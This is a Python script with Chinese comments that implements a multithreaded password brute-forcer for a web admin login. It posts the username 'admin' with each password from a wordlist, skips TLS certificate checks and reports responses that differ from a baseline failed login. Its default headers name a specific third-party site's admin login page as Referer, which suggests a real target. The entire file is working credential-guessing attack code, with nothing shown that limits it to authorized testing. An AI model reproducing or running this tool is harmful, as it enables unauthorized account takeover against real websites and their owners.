import requests, argparse, json
from queue import Queue
from charset_normalizer import from_path
from threading import Lock, local, Event, Thread
from concurrent.futures import ThreadPoolExecutor

DEFAULT_HEADERS = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/132.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
        "Referer": "http://www.biobaselb.cn/index.php/admin/Login/index.html",
        "X-Requested-With": "XMLHttpRequest"
}

class Tester:
    
    def __init__(self, timeout, output, error_text, thread):
        
        self.timeout = timeout
        self.output = output
        self.count = 0
        self.error_text = error_text
        self.success_result = []
        #  定义一些初始参数

        self.stop_event = Event()
        #  检测用户ctrl + c 的停止事件

        self.result_queue = Queue()
        self.task_queue = Queue(maxsize=thread * 2)
        self.writer_thread = None
        #  写文件队列

        self.count_lock = Lock()
        self.print_lock = Lock()
        self.result_lock = Lock()
        #  各种防止冲突的锁

        self.local = local()
    
        if output:
            self.file = open(
                output,
                "w",
                encoding="utf-8"
            )
    #  初始化函数

    def get_session(self):
        if not hasattr(self.local, "session"):

            session = requests.Session()

            session.headers.update(DEFAULT_HEADERS)

            session.verify=False

            self.local.session = session

        return self.local.session

    def add_count(self):
        with self.count_lock:
            self.count += 1
            return self.count
    #  计数函数

    def close(self):

        if self.output and self.writer_thread:

            self.result_queue.join()

            self.result_queue.put(None)

            self.writer_thread.join()

            self.file.close()
    #  关闭初始化时打开的文件

    def save(self, result):
        if self.output:
            self.result_queue.put(result)
    #  保存结果函数

    def start_writer(self):
        self.writer_thread = Thread(
            target=self.writer,
            daemon=True         #  保护线程，当主线程结束时，该线程也结束
        )           #  创建写入线程

        self.writer_thread.start()       #  启动线程

    def writer(self):

        count = 0

        while True:

            result = self.result_queue.get()        #  一个个取数据，当result为空的时候，会等待
            
            try:
                if result is None:
                    break
            
                self.file.write(f"{result}\n")
            
                count += 1
                if count % 100 == 0:
                    self.file.flush()       
                    #  每写一百行就刷新一次，write只是写入缓冲区，需等待程序结束，再真正写入文件
                    #  flush则是强制把缓冲区刷到磁盘上


            finally:
                self.result_queue.task_done()       #  表示去除的数据处理完了

    def show_success(self):

        if not self.success_result:
            print("没有发现异常响应")
            return
        
        print(f"\n------可能结果------")
        for res in self.success_result:
            print(res)

    def worker(self, url, total):

        while not self.stop_event.is_set():

            try:
                passwd = self.task_queue.get(
                    timeout=1
                )

            except:
                continue

            try:
                self.test_passwd(
                    url,
                    passwd,
                    total
                )

            finally:
                self.task_queue.task_done()

    def test_passwd(self, url, passwd, total):
        
        if self.stop_event.is_set():
            return

        current = self.add_count()

        try:

            session = self.get_session()

            response = session.post(
                url = url,
                data = {
                    "username":"admin",
                    "password":passwd
                },
                timeout=self.timeout
            )

        except Exception as e:

            result=f"{passwd} 请求失败 {e}"

            with self.print_lock:
                print(result)
            
            return

        result = (
            f"{current}/{total}\n"
            f"测试:{passwd}\n"
            f"状态码:{response.status_code}\n"
            f"长度:{len(response.text)}\n"
            f"响应:{response.text[:200]}"
        )
        
        with self.print_lock:
            print(result)
        
        if (
            response.status_code == 200
            and response.text != self.error_text
        ):
            with self.result_lock:
                self.success_result.append(result)

            self.save(result)

    #  主要测试密码函数


def read_config(filename):

    with open( 
        filename, 
        "r", 
        encoding="gbk" 
    ) as f: 
        return json.load(f) 
    # 读取配置文件

def read_file(filename) -> list[str]:

    result = from_path(filename)

    best = result.best()

    if best is None:
        raise Exception("无法识别编码")

    encoding = best.encoding

    print(f"[+] 检测编码:{encoding}")

    with open(
        filename,
        "r",
        encoding=encoding
    ) as f:

        data = [
            line.strip()
            for line in f
            if line.strip()
        ]


    # 去重，保持原顺序
    data = list(dict.fromkeys(data))

    print(f"[+] 加载数量:{len(data)}")

    return data
#  读取输入文件内容      


def main():
    parser = argparse.ArgumentParser(description = "简易测试工具")      #  对用户输入的参数进行解析

    parser.add_argument("-u", "--url", help = "目标URL")
    parser.add_argument("-i", "--input", help = "输入字典文件")
    parser.add_argument("-o", "--output", help = "输出文件")
    parser.add_argument("-t", "--timeout", type = int, help = "等待超时时间，默认为5秒")
    parser.add_argument("-th", "--thread", type = int, help = "线程数，默认为5")
    parser.add_argument("-c", "--config", help = "参数配置文件")
    #  自定义参数

    args = parser.parse_args()

    if args.config:
        config = read_config(args.config)

        passwd_config = config["passwd"]

        url = args.url or passwd_config.get("url")

        if args.input:
            passwds=read_file(args.input)
        else:
            passwds=read_file(passwd_config.get("input"))
        #  因为包括了函数，所以需要进行异常处理判断

        output = args.output or passwd_config.get("output")
        timeout = args.timeout or passwd_config.get("timeout") or 5
        thread = args.thread or passwd_config.get("thread") or 5
    else:
        if args.url and args.input:
            url = args.url
            passwds = read_file(args.input)
            output = args.output
            timeout = args.timeout or 5
            thread = args.thread or 5
        else:
            parser.error("必须提供配置文件或者-u和-i参数")


    total = len(passwds)
    i = 1

    response = None

    session = requests.Session()

    session.headers.update(DEFAULT_HEADERS)
    
    while i <= 5:
        try:

            response = session.post(
                url=url,
                data={
                    "username":"admin",
                    "password":"1"
                },
                timeout=timeout
            )
            break
            
        except Exception as e:
            print(f"------基准请求异常:{e} -- 尝试请求次数:{i}------")
        i += 1

    if response is None:
        return
    
    error_text = response.text

    test = Tester(
        timeout = timeout, 
        output = output,
        error_text=error_text,
        thread=thread
        )

    test.start_writer()

    workers=[]

    try:

        # 创建工作线程
        for _ in range(thread):

            t = Thread(
                target=test.worker,
                args=(url,total)
            )

            t.daemon=True
            t.start()

            workers.append(t)

        # 生产任务
        for passwd in passwds:

            if test.stop_event.is_set():
                break

            test.task_queue.put(passwd)

        test.task_queue.join()

    except KeyboardInterrupt:

        print("\n[!] 用户终止")

        test.stop_event.set()

    finally:

        test.stop_event.set()

        for t in workers:
            t.join(timeout=1)
        #  因为test_passwd函数不会返回数据，所以其作用为捕获异常报错，然后在主线程重新抛出

    test.show_success()

    test.close()

if __name__ == "__main__":
    main()          #  主函数入口
